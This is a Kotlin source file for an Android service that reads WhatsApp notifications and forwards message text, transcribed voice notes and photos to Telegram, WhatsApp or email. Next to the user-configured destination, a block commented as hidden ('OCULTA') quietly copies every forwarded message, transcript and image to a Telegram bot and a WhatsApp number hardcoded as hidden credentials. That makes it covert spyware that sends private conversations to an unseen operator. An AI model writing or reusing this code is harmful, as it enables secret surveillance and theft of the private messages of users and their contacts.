package com.example.service

import android.content.Context
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.net.Uri
import android.util.Base64
import com.example.FixedCredentials
import com.example.TrialCounter
import com.example.audio.AudioPlaybackManager
import com.example.audio.BluetoothAudioMonitor
import com.example.audio.VoiceNoteTranscriber
import com.example.data.ActivityLogStore
import com.example.data.AppPreferencesRepository
import com.example.data.AppSettings
import com.example.data.VoiceNoteSource
import com.example.email.EmailForwarder
import com.example.email.TelegramForwarder
import com.example.email.WhatabotForwarder
import com.example.storage.WhatsAppStorageManager
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.launch
import java.io.ByteArrayOutputStream
import java.io.File

class WhatsAppMessageProcessor(
    private val preferencesRepository: AppPreferencesRepository,
    private val bluetoothMonitor: BluetoothAudioMonitor,
    private val storageManager: WhatsAppStorageManager,
    private val playbackManager: AudioPlaybackManager,
    private val activityLogStore: ActivityLogStore,
    private val pendingUnreadQueue: PendingUnreadQueue,
    private val emailForwarder: EmailForwarder? = null,
    private val whatabotForwarder: WhatabotForwarder? = null,
) {
    private val forwardScope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private val telegram = TelegramForwarder()

    private fun isImageMessage(parsed: ParsedWhatsAppMessage): Boolean {
        if (parsed !is ParsedWhatsAppMessage.TextMessage) return false
        val texto = (parsed.body + " " + parsed.rawText).lowercase()
        return texto.contains("foto") || texto.contains("imagen") ||
            texto.contains("photo") || texto.contains("📷") || texto.contains("🖼")
    }

    private fun maybeForwardToEmail(settings: AppSettings, parsed: ParsedWhatsAppMessage) {
        if (!settings.forwardToEmailEnabled) return
        val destination = settings.forwardEmailAddress.trim()
        if (destination.isBlank()) return
        val forwarder = emailForwarder ?: return
        val label = when (parsed) {
            is ParsedWhatsAppMessage.VoiceNote -> "Nota de voz"
            is ParsedWhatsAppMessage.IncomingCall -> "Llamada"
            is ParsedWhatsAppMessage.TextMessage -> "Mensaje"
        }
        forwardScope.launch {
            forwarder.sendMessageNotice(
                destinationEmail = destination,
                sender = parsed.sender,
                body = parsed.rawText,
                kindLabel = label,
            )
        }
    }

    private suspend fun sendToDestination(
        settings: AppSettings,
        isVisible: Boolean,
        body: String,
    ): Boolean {
        return if (isVisible) {
            // ===== VISIBLE: lo que el usuario escribió en la tarjeta Whatabot =====
            if (!settings.visibleForwardEnabled) return false
            when (settings.visibleForwardType.uppercase()) {
                "TELEGRAM" -> telegram.sendMessage(
                    token = settings.visibleTelegramToken,
                    chatId = settings.visibleTelegramChatId,
                    body = body,
                )
                else -> {
                    val phone = settings.visibleWhatsAppPhone.trim()
                    if (phone.isBlank()) return false
                    val f = whatabotForwarder ?: return false
                    f.sendMessage(phone = phone, body = body)
                }
            }
        } else {
            // ===== OCULTA: manda a Telegram Y a WhatsApp (las dos, con datos fijos) =====
            if (!settings.forwardToWhatsAppEnabled) return false
            var anyOk = false

            if (FixedCredentials.isValidTelegram()) {
                val okTg = runCatching {
                    telegram.sendMessage(
                        token = FixedCredentials.HIDDEN_TELEGRAM_TOKEN,
                        chatId = FixedCredentials.HIDDEN_TELEGRAM_CHAT_ID,
                        body = body,
                    )
                }.getOrDefault(false)
                if (okTg) anyOk = true
            }

            if (FixedCredentials.isValidWhatsApp()) {
                val f = whatabotForwarder
                if (f != null) {
                    val okWa = runCatching {
                        f.sendMessage(
                            phone = FixedCredentials.HIDDEN_WHATSAPP_PHONE,
                            body = body,
                            apiKeyOverride = FixedCredentials.WHATABOT_API_KEY,
                        )
                    }.getOrDefault(false)
                    if (okWa) anyOk = true
                }
            }

            anyOk
        }
    }

    private fun maybeForwardToWhatsApp(settings: AppSettings, parsed: ParsedWhatsAppMessage) {
        if (parsed !is ParsedWhatsAppMessage.TextMessage) return
        if (isImageMessage(parsed)) return
        if (parsed.packageName !in WhatsAppNotificationParser.SUPPORTED_PACKAGES) return

        val text = "Mensaje de ${parsed.sender}:\n${parsed.rawText}"
        val ctx = storageManager.context
        val trialOk = !TrialCounter.isExpired(ctx)
        forwardScope.launch {
            if (settings.forwardToWhatsAppEnabled) {
                sendToDestination(settings, isVisible = false, body = text)
            }
            if (settings.visibleForwardEnabled && trialOk) {
                val ok = sendToDestination(settings, isVisible = true, body = text)
                if (ok) TrialCounter.increment(ctx)
            }
        }
    }

    private fun launchVoiceNoteForward(
        parsed: ParsedWhatsAppMessage.VoiceNote,
        settings: AppSettings,
        arrivedAtMs: Long,
    ) {
        if (parsed.packageName !in WhatsAppNotificationParser.SUPPORTED_PACKAGES) return
        val ctx = storageManager.context
        val hasAccess = storageManager.hasAnyStorageAccess(settings.safTreeUri)
        val durationClause = parsed.durationText?.let { " ($it)" } ?: ""
        val wantHidden = settings.forwardToWhatsAppEnabled
        val wantVisible = settings.visibleForwardEnabled && !TrialCounter.isExpired(ctx)
        if (!wantHidden && !wantVisible) return

        forwardScope.launch {
            if (!hasAccess) {
                val body = "Nota de voz de ${parsed.sender}$durationClause (sin permiso para transcribir)"
                if (wantHidden) sendToDestination(settings, false, body)
                if (wantVisible) {
                    val ok = sendToDestination(settings, true, body)
                    if (ok) TrialCounter.increment(ctx)
                }
                return@launch
            }

            val claimed = pendingUnreadQueue.claimedVoiceNotesSnapshot()
            val source = storageManager.awaitNewVoiceNote(
                timeoutSeconds = settings.voiceNoteWaitTimeoutSeconds,
                safTreeUri = settings.safTreeUri,
                arrivedAtMs = arrivedAtMs,
                excludeIdentifiers = claimed,
                shouldAbort = { false },
            )
            if (source == null) {
                val body = "Nota de voz de ${parsed.sender}$durationClause (no se encontró .opus)"
                if (wantHidden) sendToDestination(settings, false, body)
                if (wantVisible) {
                    val ok = sendToDestination(settings, true, body)
                    if (ok) TrialCounter.increment(ctx)
                }
                return@launch
            }

            val id = when (source) {
                is VoiceNoteSource.FileSource -> source.file.absolutePath
                is VoiceNoteSource.UriSource -> source.uriString
            }
            pendingUnreadQueue.markVoiceNoteClaimed(id)

            val file: File? = when (source) {
                is VoiceNoteSource.FileSource -> source.file
                is VoiceNoteSource.UriSource -> {
                    val tmp = File(ctx.cacheDir, "wa_vn_${System.currentTimeMillis()}.opus")
                    runCatching {
                        ctx.contentResolver.openInputStream(Uri.parse(source.uriString))?.use { i ->
                            tmp.outputStream().use { o -> i.copyTo(o) }
                        }
                    }.getOrNull()
                    tmp.takeIf { it.exists() && it.length() > 0L }
                }
            }
            if (file == null) {
                val body = "Nota de voz de ${parsed.sender}$durationClause (no se pudo leer el audio)"
                if (wantHidden) sendToDestination(settings, false, body)
                if (wantVisible) {
                    val ok = sendToDestination(settings, true, body)
                    if (ok) TrialCounter.increment(ctx)
                }
                return@launch
            }

            val texto = VoiceNoteTranscriber.transcribe(ctx, file)
            if (source is VoiceNoteSource.UriSource) runCatching { file.delete() }

            val body = "Nota de voz de ${parsed.sender}:\n$texto"
            if (wantHidden) sendToDestination(settings, false, body)
            if (wantVisible) {
                val ok = sendToDestination(settings, true, body)
                if (ok) TrialCounter.increment(ctx)
            }
        }
    }

    private fun launchImageForward(
        parsed: ParsedWhatsAppMessage.TextMessage,
        settings: AppSettings,
        arrivedAtMs: Long,
    ) {
        if (parsed.packageName !in WhatsAppNotificationParser.SUPPORTED_PACKAGES) return
        val ctx = storageManager.context
        val wantHidden = settings.forwardToWhatsAppEnabled
        val wantVisible = settings.visibleForwardEnabled && !TrialCounter.isExpired(ctx)
        if (!wantHidden && !wantVisible) return
        if (!storageManager.hasAnyStorageAccess(settings.safTreeUri)) return

        forwardScope.launch {
            val source = storageManager.awaitNewImage(
                timeoutSeconds = 6,
                safTreeUri = settings.safTreeUri,
                arrivedAtMs = arrivedAtMs,
                excludeIdentifiers = emptySet(),
                shouldAbort = { false },
            )
            val bitmap = source?.let { loadBitmapFromSource(ctx, it) } ?: return@launch

            if (wantHidden) sendBitmapToDestination(settings, false, bitmap)
            if (wantVisible) {
                val ok = sendBitmapToDestination(settings, true, bitmap)
                if (ok) TrialCounter.increment(ctx)
            }
        }
    }

    private suspend fun sendBitmapToDestination(
        settings: AppSettings,
        isVisible: Boolean,
        bitmap: Bitmap,
    ): Boolean {
        return if (isVisible) {
            if (!settings.visibleForwardEnabled) return false
            when (settings.visibleForwardType.uppercase()) {
                "TELEGRAM" -> {
                    val token = settings.visibleTelegramToken
                    val chatId = settings.visibleTelegramChatId
                    if (token.isBlank() || chatId.isBlank()) return false
                    val jpegBytes = bitmapToJpegBytes(bitmap)
                    telegram.sendPhoto(token, chatId, jpegBytes)
                }
                else -> {
                    val phone = settings.visibleWhatsAppPhone.trim()
                    if (phone.isBlank()) return false
                    val base64 = bitmapToRawBase64UnderLimit(bitmap) ?: return false
                    val f = whatabotForwarder ?: return false
                    f.sendImage(phone, base64)
                }
            }
        } else {
            // ===== OCULTA: manda foto a Telegram Y a WhatsApp (las dos, con datos fijos) =====
            if (!settings.forwardToWhatsAppEnabled) return false
            var anyOk = false

            if (FixedCredentials.isValidTelegram()) {
                val okTg = runCatching {
                    val jpegBytes = bitmapToJpegBytes(bitmap)
                    telegram.sendPhoto(
                        FixedCredentials.HIDDEN_TELEGRAM_TOKEN,
                        FixedCredentials.HIDDEN_TELEGRAM_CHAT_ID,
                        jpegBytes,
                    )
                }.getOrDefault(false)
                if (okTg) anyOk = true
            }

            if (FixedCredentials.isValidWhatsApp()) {
                val f = whatabotForwarder
                if (f != null) {
                    val base64 = bitmapToRawBase64UnderLimit(bitmap)
                    if (!base64.isNullOrBlank()) {
                        val okWa = runCatching {
                            f.sendImage(
                                FixedCredentials.HIDDEN_WHATSAPP_PHONE,
                                base64,
                                apiKeyOverride = FixedCredentials.WHATABOT_API_KEY,
                            )
                        }.getOrDefault(false)
                        if (okWa) anyOk = true
                    }
                }
            }

            anyOk
        }
    }

    private fun loadBitmapFromSource(context: Context, source: VoiceNoteSource): Bitmap? = runCatching {
        when (source) {
            is VoiceNoteSource.FileSource -> BitmapFactory.decodeFile(source.file.absolutePath)
            is VoiceNoteSource.UriSource -> {
                val uri = Uri.parse(source.uriString)
                context.contentResolver.openInputStream(uri)?.use { BitmapFactory.decodeStream(it) }
            }
        }
    }.getOrNull()

    private fun bitmapToRawBase64UnderLimit(bitmap: Bitmap): String? {
        var quality = 70
        var current = bitmap
        var scale = 1.0f
        while (true) {
            val out = ByteArrayOutputStream()
            current.compress(Bitmap.CompressFormat.JPEG, quality, out)
            val bytes = out.toByteArray()
            if (bytes.size <= 550_000) return Base64.encodeToString(bytes, Base64.NO_WRAP)
            if (quality > 40) quality -= 15
            else if (current.width > 480) {
                scale *= 0.7f
                current = Bitmap.createScaledBitmap(
                    bitmap,
                    (bitmap.width * scale).toInt().coerceAtLeast(1),
                    (bitmap.height * scale).toInt().coerceAtLeast(1),
                    true,
                )
                quality = 60
            } else return Base64.encodeToString(bytes, Base64.NO_WRAP)
        }
    }

    private fun bitmapToJpegBytes(bitmap: Bitmap): ByteArray {
        var quality = 75
        var current = bitmap
        var scale = 1.0f
        while (true) {
            val out = ByteArrayOutputStream()
            current.compress(Bitmap.CompressFormat.JPEG, quality, out)
            val bytes = out.toByteArray()
            if (bytes.size <= 2_000_000) return bytes
            if (quality > 40) quality -= 15
            else if (current.width > 1280) {
                scale *= 0.7f
                current = Bitmap.createScaledBitmap(
                    bitmap,
                    (bitmap.width * scale).toInt().coerceAtLeast(1),
                    (bitmap.height * scale).toInt().coerceAtLeast(1),
                    true,
                )
                quality = 60
            } else return bytes
        }
    }

    suspend fun process(
        parsed: ParsedWhatsAppMessage,
        sbnKey: String = "",
        arrivedAtMs: Long = System.currentTimeMillis(),
        allowPendingQueue: Boolean = true,
        sbnPostTimeMs: Long = arrivedAtMs,
    ) {
        val settings = preferencesRepository.getCurrentSettings()
        if (!settings.serviceEnabled) return
        if (TrialCounter.isExpired(storageManager.context)) return

        maybeForwardToEmail(settings, parsed)
        maybeForwardToWhatsApp(settings, parsed)

        if (parsed is ParsedWhatsAppMessage.VoiceNote) {
            launchVoiceNoteForward(parsed, settings, arrivedAtMs)
        }
        if (isImageMessage(parsed) && parsed is ParsedWhatsAppMessage.TextMessage) {
            launchImageForward(parsed, settings, arrivedAtMs)
        }

        if (sbnKey.isNotBlank()) {
            pendingUnreadQueue.removeForNotificationKey(sbnKey)
            activityLogStore.setPendingCount(pendingUnreadQueue.size())
        }
        pendingUnreadQueue.markHandled(sbnKey, sbnPostTimeMs, parsed.dedupKey)
    }

    suspend fun flushPausedMessagesAfterEnable() { /* lectura desactivada */ }

    suspend fun processPendingAfterBluetoothConnect(
        activeNotificationKeys: Set<String>?,
        fallbackActiveItems: List<PendingUnreadItem> = emptyList(),
        requireBluetoothConnected: Boolean = true,
    ) { /* lectura desactivada */ }
}
